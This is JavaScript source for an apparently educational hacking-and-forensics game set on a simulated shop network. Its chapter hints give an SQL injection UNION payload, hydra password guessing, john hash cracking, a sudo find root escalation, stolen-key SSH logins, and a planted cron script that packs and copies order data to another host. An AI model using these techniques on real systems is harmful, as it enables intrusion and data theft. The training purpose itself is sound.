          { name: "jonas", pass: X.miraPw + "j", role: "customer" },
          { name: "support", pass: X.supportPw, role: "admin" }
        ],
        secret: 'Saved note on this account: "web01 does the pulling now. Same hour every night, 02:17. Leave the shop alone while it runs."',
        backup: `Release notes, web01

The deploy password is back to the simple one, a word and the year, until the
release is out. I will change it after. Please do not tell Mira.

Jonas
`
      },
      files: {
        "/home/deploy/todo.txt": f("- release 4.2\n- change the deploy password (again)\n- ask who added the second logrotate job, it was not me\n", "deploy"),
        "/srv/orders/today.csv": f("order,customer,card,total\n", "root", 416),
        ...implant ? {
          [IMPLANT]: f(`17 2 * * * root ${SCRIPT}
`),
          [SCRIPT]: f(`#!/bin/bash
# collect the day, hand it on, leave nothing here
tar czf /tmp/.o.tgz /srv/orders
scp -i /root/.cache/id_sync /tmp/.o.tgz mira@files01:${STAGE}/
rm /tmp/.o.tgz
`, "root", 448),
          "/root/.cache/id_sync": f(keyFile(MIRA_KEY), "root", 384)
        } : {}
      }
    });
    const keyOpen = c3.choices.mira !== "lock" && !(scars && night?.closed?.key);
    const files = w.addHost({
      name: "files01",
      ips: ["10.10.10.30", "10.10.20.30"],
      dns: ["files.tayri.lab"],
      role: "File server",
      services: [{ name: "ssh" }],
      users: { ...opsAccess, mira: { pass: X.miraPw, groups: ["adm"], gecos: "Mira, file server", keys: ["KEY-mira-laptop", ...keyOpen ? [MIRA_KEY] : []] } },
      sudoers: opsSudo,
      files: {
        "/home/mira/rota.txt": f(`On call, file server

${dayOf(c3, 6)} to ${dayOf(c3, 4)}   MIRA AWAY. No laptop, no phone. Nora covers.
Other nights             Mira, from home, daytime only.
`, "mira"),
        "/home/mira/inbox.txt": f("From: Jonas\nDid you set up a sync from web01 to your box? I see jobs in the log.\n\nFrom: Mira\nNo. I thought that was yours.\n", "mira"),
        "/srv/share/README.txt": f("Shared files. Ask Mira for a folder.\n", "mira"),
        [STAGE + "/note.txt"]: f(`seven, eight, all here. one to go.
last pull tonight, same hour. then wipe this box and web01.
buyer wants them locked. pass is the shop one, a dash, then the hour as 4 digits.
-- hush
`, "mira"),
        [STAGE + "/orders-n7.enc"]: f(X.archives[7], "mira"),
        [STAGE + "/orders-n8.enc"]: f(X.archives[8], "mira")
      }
    });
    files.fs.get("/home/mira").mode = 488;
    const db2 = w.addHost({ name: "db01", ips: ["10.10.10.40"], role: "Database", services: [{ name: "ssh", passwords: "no" }, { name: "mysql", port: 3306, product: "MySQL", version: "8.0.35", bind: "127.0.0.1" }], users: { ...opsUser } });
    const old = w.addHost({
      name: "old01",
      ips: [OLD],
      role: "Not on the list",
      os: "Debian GNU/Linux 9",
      services: [{ name: "ssh", version: "7.4p1" }],
      users: { ecrane: { pass: X.supportPw, gecos: "Elias Crane, systems" } },
      sudoers: ["ecrane ALL=(ALL) NOPASSWD: ALL"],
      files: {
        "/home/ecrane/.hush/log.txt": f(`support on the shop is me. deploy was open, thank you jonas.
mira's sync key works on files01, so it will look like mira.
n1 ok  n2 ok  n3 ok  n4 ok  n5 ok  n6 ok  n7 ok  n8 ok
n9 tonight, then done.
`, "ecrane", 384),
        "/home/ecrane/.hush/draft.txt": f(`To: the buyer

Nine nights of orders, names and cards, one price.

I told them three times to switch this machine off. They closed the ticket
and let me go instead. It is still on. That is how you are getting this.

E.C.
`, "ecrane", 384),
        "/home/ecrane/handover.txt": f(`old01 handover
1. Move the backups to files01. Done.
2. Remove my accounts. Asked twice.
3. SWITCH THIS MACHINE OFF. Asked three times.
`, "ecrane")
      }
    });
    Object.assign(old.fw, { on: true, def: "deny", touched: true, rules: [{ act: "allow", port: "22", from: "10.10.10.30" }] });
    old.fs.get("/home/ecrane/.hush").owner = "ecrane";
    old.fs.get("/home/ecrane/.hush").mode = 448;
    delete w.dns.old01;
    history(w, c3, { web: web3, files, old });
    if (scars && night) {
      if (night.closed.deploy === "password-off") {
        web3.fs.put("/etc/ssh/sshd_config", web3.fs.read("/etc/ssh/sshd_config").replace("PasswordAuthentication yes", "PasswordAuthentication no"));
        web3.startSvc("ssh");
      }
      if (night.closed.deploy === "locked") {
        web3.users.deploy.locked = true;
        web3.syncUsers();
      }
      if (night.closed.deploy === "changed") {
        web3.users.deploy.pass = X.miraPw + "d";
        web3.syncUsers();
      }
      if (night.closed.deploy === "sudo") web3.fs.put("/etc/sudoers", web3.fs.read("/etc/sudoers").replace(/^deploy .*\n/m, ""));
      if (night.lost.includes("web")) {
        web3.addUser("support", { uid: 0 });
        w.log(web3, "auth", "useradd[4410]: new user: name=support, uid=0", { ip: INTRUDER, user: "support", type: "useradd", sev: "high" });
      }
    }
    unpackHome(c3, me, seat === "learner" ? "learner" : "analyst");
    return { me, web: web3, files, db: db2, old, live() {
      detectors(w);
      customers(w);
    } };
  }
  function history(w, c3, { web: web3, files, old }) {
    const ssh = (h2, user, ip, t2, how) => w.log(h2, "auth", `sshd[${2e3 + t2 % 7e3}]: Accepted ${how} for ${user} from ${ip} port ${3e4 + t2 % 2e4} ssh2`, { ip, user, type: "ssh_ok", sev: "info", t: t2 });
    const rows2 = [];
    const at = (t2, fn) => rows2.push([t2, fn]);
    const first = nightAt(c3, 1) - 26 * 36e5;
    at(first, (t2) => w.log(files, "sys", `vpn: session opened for ecrane from ${INTRUDER}, routed to ${OLD}`, { ip: INTRUDER, user: "ecrane", type: "vpn", sev: "info", t: t2 }));
    for (let k = 0; k < 9; k++) at(first + 9e5 + k * 4e3, (t2) => w.log(web3, "auth", `sshd[1811]: Failed password for deploy from ${INTRUDER} port 40112 ssh2`, { ip: INTRUDER, user: "deploy", type: "ssh_fail", sev: "low", t: t2 }));
    for (let n = 1; n <= 8; n++) {
      at(nightAt(c3, n), (t2) => ssh(web3, "deploy", INTRUDER, t2, "password"));
      at(nightAt(c3, n, 140), (t2) => ssh(files, "mira", OLD, t2, "publickey"));
      const day = nightAt(c3, n) + 7.4 * 36e5;
      at(day, (t2) => ssh(web3, "deploy", "10.10.20.42", t2, "password"));
      if (n < 3 || n > 5) at(day + 15e5, (t2) => ssh(files, "mira", "10.10.20.41", t2, "publickey"));
      if (c3.choices.implant === "watch") at(nightAt(c3, n, 65), (t2) => w.log(web3, "proc", `audit: EXECVE uid=0 a0="${SCRIPT}" reports to ${OLD}:22`, { user: "root", type: "beacon", sev: "med", t: t2, ip: OLD }));
    }
    rows2.filter(([t2]) => t2 < c3.start).sort((a, b) => a[0] - b[0]).forEach(([t2, fn]) => fn(t2));
    void old;
  }

  // src/campaign/night.js
  function deployShut(web3, c3) {
    const u = web3.users.deploy;
    if (!u || u.locked || u.nologin) return "locked";
    if (web3.sshConf?.passwordauthentication === "no") return "password-off";
    if (u.pass !== c3.facts.deployPw) return "changed";
    if (!sudoRules(web3, u).some((r) => r.cmds.some((q) => q === "ALL" || q.endsWith("/find")))) return "sudo";
    if (!web3.svc.ssh.active || !web3.fwAllows("203.0.113.201", 22) || web3.isolated) return "firewall";
    return null;
  }
  var implantGone = (web3) => !web3.fs.read(IMPLANT).split("\n").some((l2) => l2[0] !== "#" && l2.includes(SCRIPT)) || !web3.fs.get(SCRIPT) || !web3.fs.get("/root/.cache/id_sync");
  var keyShut = (files) => !files.users.mira || !!files.users.mira.nologin || !files.fs.read("/home/mira/.ssh/authorized_keys").includes(MIRA_KEY) || files.sshConf?.pubkeyauthentication === "no" || !files.svc.ssh.active || !files.fwAllows(OLD, 22) || !!files.isolated;
  var shopUp = (web3) => web3.svc.nginx.active && !web3.isolated && web3.fwAllows("198.51.100.14", 80);
  var PREP = { beginner: 300, standard: 210, expert: 120 };
  var NinthNight = class {
    constructor(w, net, c3, { level = "standard", say: say2 = () => {
    }, onTick = () => {
    }, onEnd = () => {
    } } = {}) {
      Object.assign(this, { w, web: net.web, files: net.files, c: c3, say: say2, onTick, onEnd });
      this.wary = c3.choices.implant === "pull";
      this.left = Math.round(PREP[level] * (this.wary ? 0.75 : 1));
      this.ip = INTRUDER;
      this.hops = this.wary ? 3 : 2;
      this.down = 0;
      this.over = false;
      this.lost = [];
      this.ways = {
        deploy: { at: 0, shut: 0, done: false },
        implant: { at: 0, shut: 0, done: this.wary },
        key: { at: 0, shut: 0, done: c3.choices.mira === "lock" }
      };
    }
    start() {
      this.run().catch((e) => {
        if (e?.name !== "AbortError") console.error(e);
      });
    }
    async run() {
      while (this.left > 0) {
        await this.w.sleep(1e3);
        this.left--;
        this.onTick(this.left);
        if (this.left === 60) this.say("One minute. Shut what you can reach.");
        this.watchShop();
      }
      this.say(this.wary ? "They are here, and they are careful. They know someone pulled their script." : "They are here. Same hour as always.");
      while (!Object.values(this.ways).every((x) => x.done)) {
        await this.w.sleep(5e3 + rand(0, 1500));
        this.tick();
      }
      this.finish();
    }
    watchShop(n = 1) {
      if (!shopUp(this.web)) {
        this.down += n;
        if (this.down >= 20 && !this.warned) {
          this.warned = true;
          this.say("The shop is dark. Customers are being turned away. Bring it back.");
        }
      }
    }
    blocked(way, why) {
      if (++way.shut === 1) this.say(why);
      if (way.shut >= 3) way.done = true;
    }
    lose(what, line) {
      if (!this.lost.includes(what)) {
        this.lost.push(what);
        this.say(line, "bad");
      }
    }
    tick() {
      const { w, web: web3, files, c: c3 } = this, { deploy, implant, key } = this.ways;
      this.watchShop(6);
      if (!deploy.done) {
        if (deploy.pid && !web3.procs.some((p) => p.pid === deploy.pid)) {
          deploy.pid = null;
          deploy.at = 0;
          this.say("You cut their session on web01. They are dialing back in.");
        }
        const shut = deployShut(web3, c3);
        if (shut && shut !== "sudo") {
          if (shut !== "firewall" && web3.fwAllows(this.ip, 22)) web3.sshAuth("deploy", { pass: c3.facts.deployPw + (shut === "locked" ? "" : "!") }, this.ip);
          deploy.at = 0;
          this.blocked(deploy, "Jonas's account no longer opens web01 for them.");
        } else if (!web3.fwAllows(this.ip, 22)) {
          if (this.hops-- > 0) {
            this.ip = `203.0.113.${rand(70, 240)}`;
            this.say(`You blocked their address. They came back as ${this.ip}. An address is cheap. Take away the way in.`);
          } else this.blocked(deploy, "They are out of addresses.");
        } else if (deploy.at === 0) {
          const a = web3.sshAuth("deploy", { pass: c3.facts.deployPw }, this.ip);
          if (a.ok) {
            deploy.pid = a.pid;
            deploy.at = 1;
            this.say(`Login on web01. deploy, from ${this.ip}. That is not Jonas.`, "warn");
          }
        } else if (shut === "sudo") this.blocked(deploy, "They are in as deploy and cannot become root. The orders are out of their reach.");
        else if (deploy.at === 1) {
          w.log(web3, "proc", "audit: uid change 1001 -> 0 exe=/bin/bash", { type: "privesc", sev: "high", user: "deploy", ip: this.ip });
          w.emit("priv", { host: "web01", user: "root" });
          web3._owned = true;
          deploy.at = 2;
          this.say("They are root on web01. You have seconds. Kill the session or lose the orders.", "warn");
        } else {
          web3.addUser("support", { uid: 0 });
          w.log(web3, "auth", `useradd[4410]: new user: name=support, uid=0`, { ip: this.ip, user: "support", type: "useradd", sev: "high" });
          w.emit("user", { host: "web01", user: "support" });
          deploy.done = true;
          this.lose("web", "The ninth night of orders is gone, and they left an account behind on web01.");
        }
      }
      if (!implant.done) {
        if (implantGone(web3)) this.blocked(implant, "Their script on web01 never ran.");
        else if (keyShut(files)) {
          w.log(web3, "proc", `audit: EXECVE uid=0 a0="${SCRIPT}" exit=1`, { type: "beacon", sev: "med", user: "root", ip: OLD });
          this.blocked(implant, "Their script ran on web01, but files01 would not take the delivery.");
        } else if (implant.at++ < 2) {
          w.log(web3, "proc", `audit: EXECVE uid=0 a0="${SCRIPT}" reports to ${OLD}:22`, { type: "beacon", sev: "high", user: "root", ip: OLD });
          this.say(implant.at === 1 ? "The script you left on web01 just woke up. It is packing the orders." : "It is about to send them.", "warn");
        } else {
          implant.done = true;
          this.lose("web", "The script finished. The ninth night of orders left web01.");
        }
      }
      if (!key.done) {
        if (key.pid && !files.procs.some((p) => p.pid === key.pid)) {
          key.pid = null;
          key.at = 0;
        }
        if (keyShut(files)) {
          if (files.fwAllows(OLD, 22)) w.log(files, "auth", `sshd[7719]: Connection closed by authenticating user mira ${OLD} port 40990 [preauth]`, { ip: OLD, user: "mira", type: "ssh_fail", sev: "low" });
          key.at = 0;
          this.blocked(key, "files01 refused the stolen key.");
        } else if (key.at === 0) {
          const a = files.sshAuth("mira", { key: MIRA_KEY }, OLD);
          if (a.ok) {
            key.pid = a.pid;
            key.at = 1;
            this.say(files.users.mira.locked ? "Login on files01 as mira. You locked her password, but a key does not ask for one." : `Login on files01. mira, from ${OLD}.`, "warn");
          }
        } else if (key.at++ < 3) this.say(key.at === 2 ? "They are moving the stolen archives off files01." : "Last archive. Now or never.", "warn");
        else {
          files._owned = true;
          key.done = true;
          this.lose("files", "The archives left files01. Eight nights of orders are in their hands.");
        }
      }
      this.onTick(0);
    }
    finish() {
      this.over = true;
      this.result = { lost: this.lost, shopDown: this.down >= 40, closed: { deploy: deployShut(this.web, this.c), implant: implantGone(this.web), key: keyShut(this.files) } };
      this.onEnd(this.result);
      this.w.emit("night", this.result);
    }
  };

  // src/campaign/chapters.js
  var TITLE = "The Ninth Night";
  var EVIDENCE = {
    unknown: { name: "A machine nobody listed", text: `${OLD} answers on the network. It is not on the client's list, and it refuses every port you try.` },
    jonas: { name: "Jonas's note", text: "The deploy password is a word and a year. Jonas asked for it to be kept from Mira." },
    staff: { name: "The staff list", text: "Four people work here. A fifth, Elias Crane in systems, left six weeks ago. Access removed, it says." },
    support: { name: "An account called support", text: "An admin account in the shop that belongs to nobody on the staff list." },
    nights: { name: "Eight logins at 02:17", text: `Someone logs in to web01 as deploy at the same minute every night, from ${INTRUDER}.` },
    key: { name: "Mira's key in the script", text: "The hidden job on web01 sends the orders to files01 with a key that opens Mira's account." },
    note: { name: "A note signed hush", text: "Eight nights are packed and locked. One more pull tonight, then both machines get wiped." },
    relay: { name: "Mira's logins come from the wrong place", text: `Every night, Mira's account signs in to files01 from ${OLD}, the machine nobody listed.` },
    rota: { name: "Mira's rota", text: "Mira was away with no laptop on three of the eight nights. Her account logged in anyway." },
    beacon: { name: "The script reports home", text: `You left the script running. Each night it reports to ${OLD}.` },
    vpn: { name: "A login from someone who left", text: `The day before it began, ecrane opened a VPN session from ${INTRUDER}, the intruder's address.` },
    ticket: { name: "A ticket closed by its own subject", text: "The ticket to remove Elias Crane and switch off old01 was marked done. Elias Crane marked it." },
    statement: { name: "Mira's statement", text: "Mira kept her access and helped. The sync key was made by systems, years ago. She never held a copy." },
    reuse: { name: "One password, two names", text: "The support account's password also opens ecrane on old01." },
    draft: { name: "A letter to the buyer", text: "Nine nights for one price, signed E.C." }
  };
  var SUSPECTS = [
    { id: "jonas", name: "Jonas", role: "Developer", why: "Owns the deploy account. Kept the password simple and hid it from Mira." },
    { id: "mira", name: "Mira", role: "File server", why: "Her account received the orders on every one of the eight nights." },
    { id: "nora", name: "Nora", role: "Customer care", why: "Covers for Mira. Knows the customers behind the orders." },
    { id: "elias", name: "Elias Crane", role: "Systems, left six weeks ago", why: "Ran the systems, including one that is still switched on." }
  ];
  var CULPRIT = "elias";
  var PROOF = ["vpn", "ticket", "reuse", "draft"];
  function verdict(c3, who, picks) {
    const strong2 = picks.filter((x) => PROOF.includes(x)).length, n = c3.night || { lost: [] };
    if (who !== CULPRIT) return { ending: "wrong", strong: strong2 };
    return { ending: strong2 >= 2 && !n.lost.length && !n.shopDown && !c3.wrong ? "clean" : "scarred", strong: strong2 };
  }
  var keep = (net, path, text, mode2 = 420) => {
    const u = net.me.kind === "you" && net.me.users.learner ? "learner" : "analyst", p = net.me.users[u].home + "/" + path;
    if (!net.me.fs.get(p)) net.me.fs.put(p, text, { owner: u, group: u, mode: mode2 });
  };
  var staff = (c3) => `TAYRI GEAR, people with a shop account

admin    shared, kept by Mira
nora     Nora, customer care
jonas    Jonas, developer

Mira runs the file server and has no shop account.
Elias Crane (systems) left on ${dayOf(c3, 42)}. Access removed.
`;
  var scope = `SCOPE OF WORK

Client    Tayri Gear
Allowed   10.10.10.0/24, every machine in it that belongs to Tayri Gear

Machines we know about
  10.10.10.20   web01     the shop
  10.10.10.30   files01   shared files
  10.10.10.40   db01      database

If you find one of ours that is not on this list, it is in scope too.
`;
  var CHAPTERS = [
    (c3) => ({
      id: "camp-1",
      title: "The list",
      level: 2,
      time: 10,
      practice: ["recon-1"],
      place: "Tayri Gear network, from outside",
      intro: ["Tayri Gear sells rope and stoves. For eight nights, their shop has gone slow at the same minute.", "They think it is the backups. I watched the traffic. It is not the backups.", "They signed the papers this morning, so you may look, and you may touch. Only inside their network.", "Begin with what they believe they own. Then find out what is really there."],
      brief: "Tayri Gear hired you to test their network. The rules and their list of machines are in `~/case/scope.txt`.\n\nFind out what really answers in their range, and compare it with the list. Then see what the shop gives away for free.",
      goal: "Read `~/case/scope.txt`. Map `10.10.10.0/24`, find the machine that is not on their list, and find what the shop left lying in the open. Save the address of the extra machine in `~/case/unknown.txt`.",
      must: [4],
      build(w) {
        const net = buildNetwork(w, c3);
        keep(net, "case/scope.txt", scope);
        net.live();
        return { entry: { host: "tayri", user: "learner" }, net };
      },
      steps: [
        { do: "Read the rules of the job in ~/case/scope.txt.", hint: "cat ~/case/scope.txt", check: (p) => p.out(/SCOPE OF WORK/) },
        { do: "Find every machine that answers in 10.10.10.0/24.", hint: "nmap -sn 10.10.10.0/24", check: (p) => p.out(/10\.10\.10\.77/, /nmap/), say: "Four machines. Their list has three." },
        { do: "One address is not on their list. Scan it.", hint: "nmap 10.10.10.77 shows every port as filtered: something drops your packets before they arrive.", check: (p) => p.out(/10\.10\.10\.77[\s\S]*filtered/, /nmap/), say: "It hears you and says nothing. A machine that quiet was told to be. Leave it for now." },
        { do: "Look at the shop. Its robots.txt names a folder it wants kept out of sight. Read the notes in there.", hint: "curl http://shop.tayri.lab/robots.txt, then: curl http://shop.tayri.lab/backup/notes.txt", check: (p) => p.out(/a word and the/), say: "Jonas means well. That sentence is worth more to a thief than a crowbar." },
        { do: "Write the address of the extra machine to ~/case/unknown.txt. Your case folder comes with you to the next chapter.", hint: "echo 10.10.10.77 > ~/case/unknown.txt", check: (p) => p.file("tayri", "/home/learner/case/unknown.txt", /10\.10\.10\.77/) }
      ],
      finds: [
        { id: "unknown", check: (p) => p.out(/10\.10\.10\.77[\s\S]*filtered/, /nmap/) },
        { id: "jonas", check: (p) => p.out(/a word and the/) }
      ],
      outro: ["A machine they forgot, and a password they are embarrassed about.", "Keep both. We are not the first to find them."]
    }),
    (c3) => ({
      id: "camp-2",
      title: "One name too many",
      level: 3,
      time: 15,
      practice: ["web-sqli"],
      place: "The shop, shop.tayri.lab",
      intro: ["The shop knows its users by name. So should we.", "The client sent a staff list. I put it in your case folder.", "Get the shop to show you its own list. Then lay one beside the other."],
      brief: "The shop pastes whatever you type straight into its database query, so it can be made to answer other questions.\n\nPull the list of accounts out of it and compare it with `~/case/staff.txt`. If an account belongs to nobody, find out what it was used for.",
      goal: "Get the account list out of `shop.tayri.lab` and compare it with `~/case/staff.txt`. One account belongs to nobody. Get into the shop with it and read what its owner left in the admin area.",
      must: [4],
      build(w) {
        const net = buildNetwork(w, c3);
        keep(net, "case/staff.txt", staff(c3));
        net.live();
        return { entry: { host: "tayri", user: "learner" }, net };
      },
      steps: [
        { do: "Make the products page break by adding a single quote to the category.", hint: `curl -s "http://shop.tayri.lab/products?category=bags'"`, check: (p) => p.out(/SQL error/, /curl/) },
        { do: "Use UNION SELECT to print the name, password hash and role of every account.", hint: `curl -s "http://shop.tayri.lab/products?category=x' UNION SELECT name,password,role FROM users -- -"`, check: (p) => p.out(/support[\s\S]*[a-f0-9]{32}/, /union/i), say: "Now count them." },
        { do: "Compare the names with ~/case/staff.txt.", hint: "cat ~/case/staff.txt", check: (p) => p.out(/people with a shop account/), say: "support. An admin that nobody hired. Someone was here before you, and made themselves at home." },
        { do: "Crack the password hash of the account that belongs to nobody.", hint: 'echo "support:THEHASH" > ~/case/support.hash, then: john --format=raw-md5 --wordlist=/usr/share/wordlists/common.txt ~/case/support.hash', check: (p) => p.out(new RegExp(c3.facts.supportPw), /john|hashcat/), say: "Remember that password. People who break in are people. They reuse them too." },
        { do: "Log in to the shop as support and open the admin page.", hint: 'curl -s -i -d "user=support&pass=THEPASSWORD" http://shop.tayri.lab/login shows a session cookie. Then: curl -s -b "session=THECOOKIE" http://shop.tayri.lab/admin', check: (p) => p.out(/web01 does the pulling now/) }
      ],
      finds: [
        { id: "staff", check: (p) => p.out(/Elias Crane \(systems\) left/) },
        { id: "support", check: (p) => p.out(/support[\s\S]*[a-f0-9]{32}/, /union/i) }
      ],
      outro: ["02:17, every night. That is not a visitor. That is a routine.", "The note says web01 does the work. We need to be inside web01."]
    }),
    (c3) => ({
      id: "camp-3",
      title: "Eight nights",
      level: 4,
      time: 18,
      practice: ["creds-1", "privesc-1"],
      place: "Inside web01",
      intro: ["You have a name from the first day. deploy. You know what its password looks like.", "Whoever comes at 02:17 worked that out as well.", "Go in the way they went in. Then find what they left behind."],
      brief: "Jonas wrote that the **deploy** password on web01 is a word and a year. That is enough to guess it.\n\nGet in, see who else has been using the account, and find what runs on web01 at 02:17.",
      goal: "Get into **web01** as **deploy**. Find out who else uses that account, become root, and find what runs at 02:17 and which key it uses to send the orders on.",
      must: [1, 5],
      build(w) {
        const net = buildNetwork(w, c3);
        net.live();
        return { entry: { host: "tayri", user: "learner" }, net };
      },
      steps: [
        { do: "Guess the deploy password and log in to web01 over SSH.", hint: "hydra -l deploy -P /usr/share/wordlists/common.txt ssh://web01, then: ssh deploy@web01", check: (p) => p.cmds.some((x) => x.now?.host === "web01"), say: "You are in. You were loud about it. They were not." },
        { do: "Read the login log and find who else signs in as deploy, and when.", hint: `grep "Accepted password for deploy" /var/log/auth.log`, check: (p) => p.out(/Accepted password for deploy from 203\.0\.113\.66/), say: "Eight nights, one address, always 02:17. Tonight would be the ninth." },
        { do: "Become root. Check what deploy may run with sudo.", hint: "sudo -l shows find is allowed. Then: sudo find . -maxdepth 0 -exec /bin/bash -p \\;", check: (p) => p.cmds.some((x) => x.now?.host === "web01" && x.now?.user === "root") },
        { do: "Find the scheduled job that runs at 02:17.", hint: "ls /etc/cron.d, then: cat /etc/cron.d/logrotate-2", check: (p) => p.out(/17 2 \* \* \* root/), say: "Named like something boring. That is how you hide in a list." },
        { do: "Read the script it runs.", hint: "cat /root/.cache/.sync", check: (p) => p.out(/collect the day, hand it on/), say: "It packs the orders and hands them to files01. To an account called mira." },
        { do: "Read the key it uses to get into files01.", hint: "cat /root/.cache/id_sync", check: (p) => p.out(new RegExp(MIRA_KEY)) }
      ],
      finds: [
        { id: "nights", check: (p) => p.out(/Accepted password for deploy from 203\.0\.113\.66/) },
        { id: "key", check: (p) => p.out(/mira@files01/) }
      ],
      outro: ["The key belongs to Mira. I would not decide anything about Mira yet.", "I put a copy in your case folder.", "That leaves the script. You are root, and nobody is looking."],
      choice: {
        id: "implant",
        ask: "What do you do with the script?",
        options: [
          { id: "pull", label: "Pull it out now", text: "It never runs again. But they will notice, and they will come faster and more careful.", reply: "Gone. They will know by tonight." },
          { id: "watch", label: "Leave it and watch", text: "They suspect nothing, and you may learn where it reports. But it is still there when they return.", reply: "Then we let it talk. Do not forget that it is there." }
        ]
      },
      after(cc) {
        cc.home["case/id_sync"] ??= { c: `-----BEGIN OPENSSH PRIVATE KEY-----
${MIRA_KEY}
-----END OPENSSH PRIVATE KEY-----
`, m: 420 };
      }
    }),
    (c3) => ({
      id: "camp-4",
      title: "Mira's door",
      level: 3,
      time: 14,
      practice: ["privesc-1"],
      place: "files01, the file server",
      intro: ["The orders leave web01 and arrive on files01. You have the key they arrive with.", "Use it. See what is waiting on the other side.", "And look at Mira properly while you are in there. Keys do not have hands."],
      brief: "The key from web01 is in your case folder as `~/case/id_sync`. It opens the account **mira** on **files01**.\n\nFind the stolen orders, find out who has been using this account, and bring one of the archives home.",
      goal: "Use `~/case/id_sync` to get into **files01** as **mira**. Find where the stolen orders are kept and where the nightly logins come from. Copy `orders-n8.enc` into `~/case/`.",
      must: [3, 4],
      build(w) {
        const net = buildNetwork(w, c3);
        net.live();
        return { entry: { host: "tayri", user: "learner" }, net };
      },
      steps: [
        { do: "SSH ignores a private key that others can read. Fix its permissions, then log in to files01 as mira.", hint: "chmod 600 ~/case/id_sync, then: ssh -i ~/case/id_sync mira@files01", check: (p) => p.cmds.some((x) => x.now?.host === "files01") },
        { do: "Find the hidden folder where the orders are collected.", hint: "ls -la /srv/share, then: ls -la /srv/share/.stage", check: (p) => p.out(/orders-n8\.enc/), say: "Locked. Whoever did this does not trust their own hiding place." },
        { do: "Read the note next to the archives.", hint: "cat /srv/share/.stage/note.txt", check: (p) => p.out(/last pull tonight/), say: "Tonight, and then they wipe both machines. So we have until 02:17." },
        { do: "Check where the nightly logins to this account come from.", hint: `grep "Accepted publickey for mira" /var/log/auth.log`, check: (p) => p.out(/Accepted publickey for mira from 10\.10\.10\.77/), say: "There it is again. The machine nobody listed. Mira sits at .41. Someone else sits at .77." },
        { do: "Bring one archive home: copy orders-n8.enc into your own ~/case folder.", hint: "exit, then: scp -i ~/case/id_sync mira@files01:/srv/share/.stage/orders-n8.enc ~/case/", check: (p) => p.file("tayri", "/home/learner/case/orders-n8.enc", /\S{40}/) }
      ],
      finds: [
        { id: "note", check: (p) => p.out(/last pull tonight/) },
        { id: "relay", check: (p) => p.out(/Accepted publickey for mira from 10\.10\.10\.77/) },
        { id: "rota", check: (p) => p.out(/MIRA AWAY/) }
      ],
      outro: ["You broke in well. Now you stop.", "I have told the client. They gave you a chair in their operations room, and every log they have.", "From here you are on the other side of the glass."],
      after(cc) {
        cc.home["case/orders-n8.enc"] ??= { c: cc.facts.archives[8], m: 420 };
        if (cc.home["case/id_sync"]) cc.home["case/id_sync"].m = 384;
      }
    }),
    (c3) => ({
      id: "camp-5",
      title: "The other side of the glass",
      level: 3,
      time: 15,
      practice: ["def-hunt"],
      siem: true,
      place: "Operations room",
      intro: ["Every machine you walked through wrote down that you were there. It wrote them down as well.", "You have one address from web01 and one from files01. Ask the logs what else those two have done.", "Somebody opened the first door. Find the night before the first night."],
      brief: "You now sit in the **operations room** with the logs of every machine. The log search is on workspace 2.\n\nTwo addresses matter: `203.0.113.66`, which visits web01, and `10.10.10.77`, the machine nobody listed. Follow both back to where it started. Old tickets are in `~/tickets`.",
      goal: "Use the log search to follow `203.0.113.66` and `10.10.10.77` back to the day before the first night. Find whose account opened the door, then find out in `~/tickets` why that account still worked.",
      must: [2, 3],
      build(w) {
        const net = buildNetwork(w, c3, { seat: "analyst" });
        const t2 = c3.facts.ticket, put = (n, s2) => net.me.fs.put(`/home/analyst/tickets/${n}`, s2, { owner: "analyst", group: "analyst" });
        net.me.fs.mkdirp("/home/analyst/tickets", { owner: "analyst", group: "analyst" });
        put(`${t2}-offboarding.txt`, `TICKET ${t2}
Opened by   Nora, ${dayOf(c3, 42)}

Elias Crane has left. Please:
  1. disable the account ecrane everywhere, VPN included
  2. switch off old01 (${OLD}), nothing uses it any more

Status      closed, "all done"
Closed by   ecrane
`);
        put(`${t2 + 12}-printer.txt`, `TICKET ${t2 + 12}
Opened by   Nora

The printer is on fire again. Not a figure of speech.

Status      closed
Closed by   mira
`);
        put(`${t2 + 19}-slow-shop.txt`, `TICKET ${t2 + 19}
Opened by   Jonas

Shop is slow for a few minutes around 02:15 at night. Probably backups.

Status      closed, "probably backups"
Closed by   jonas
`);
        net.live();
        return { entry: { host: "soc", user: "analyst" }, net };
      },
      onLogQuery(q, r, p) {
        const saw = (fn) => r.hits.some(fn);
        if (/203\.0\.113\.66|ssh_ok/.test(q) && saw((e) => e.ip === INTRUDER && e.type === "ssh_ok")) p.marks.intruder = true;
        if (/mira|10\.10\.10\.77/.test(q) && saw((e) => e.ip === OLD && e.user === "mira")) p.marks.mira = true;
        if (q && r.hits.length < 60 && !r.groups && saw((e) => e.type === "vpn")) p.marks.vpn = true;
        if (q && saw((e) => e.type === "beacon")) p.marks.beacon = true;
      },
      steps: [
        { do: "In the log search, find the successful logins from the address that visits web01.", hint: "On workspace 2, search: type:ssh_ok ip:203.0.113.66", check: (p) => p.marks.intruder },
        { do: "See which addresses Mira's account has logged in from.", hint: "Search: type:ssh_ok user:mira | count by ip", check: (p) => p.marks.mira, say: "Two addresses, one name. One of them is Mira." },
        { do: "Now find what that outside address did on the day before the first night. Look past the deploy logins.", hint: "Search: ip:203.0.113.66 -user:deploy", check: (p) => p.marks.vpn, say: "ecrane. That name is on the staff list, under people who are gone." },
        { do: "Find out in ~/tickets why that account still works.", hint: "grep -r ecrane ~/tickets, then cat the ticket that mentions it", check: (p) => p.out(/Closed by\s+ecrane/), say: "He was asked to remove himself. He said he had." }
      ],
      finds: [
        { id: "vpn", check: (p) => p.marks.vpn },
        { id: "ticket", check: (p) => p.out(/Closed by\s+ecrane/) },
        ...c3.choices.implant === "watch" ? [{ id: "beacon", check: (p) => p.marks.beacon }] : [],
        ...has(c3, "relay") ? [] : [{ id: "relay", check: (p) => p.marks.mira }]
      ],
      outro: ["A login is not a person. Not yet. You learned that from Mira.", "And Mira is the problem now. The stolen key opens her account, and she is asleep."],
      choice: {
        id: "mira",
        ask: "What do you do about Mira's account?",
        options: [
          { id: "lock", label: "Shut her out now", text: "The stolen key stops working before tonight. So does everything Mira could have helped you with.", reply: "Done. One way in fewer. She will not thank you." },
          { id: "call", label: "Call her first", text: "She keeps her access and tells you what she knows. But the key still works, and closing it is on you tonight.", reply: "She picked up on the second ring. She is angry, and not at you." }
        ]
      },
      after(cc) {
        if (cc.choices.mira === "call" && !has(cc, "statement")) cc.evidence.push("statement");
      }
    }),
    (c3) => {
      const watch = c3.choices.implant !== "pull", key = c3.choices.mira !== "lock";
      const steps2 = [
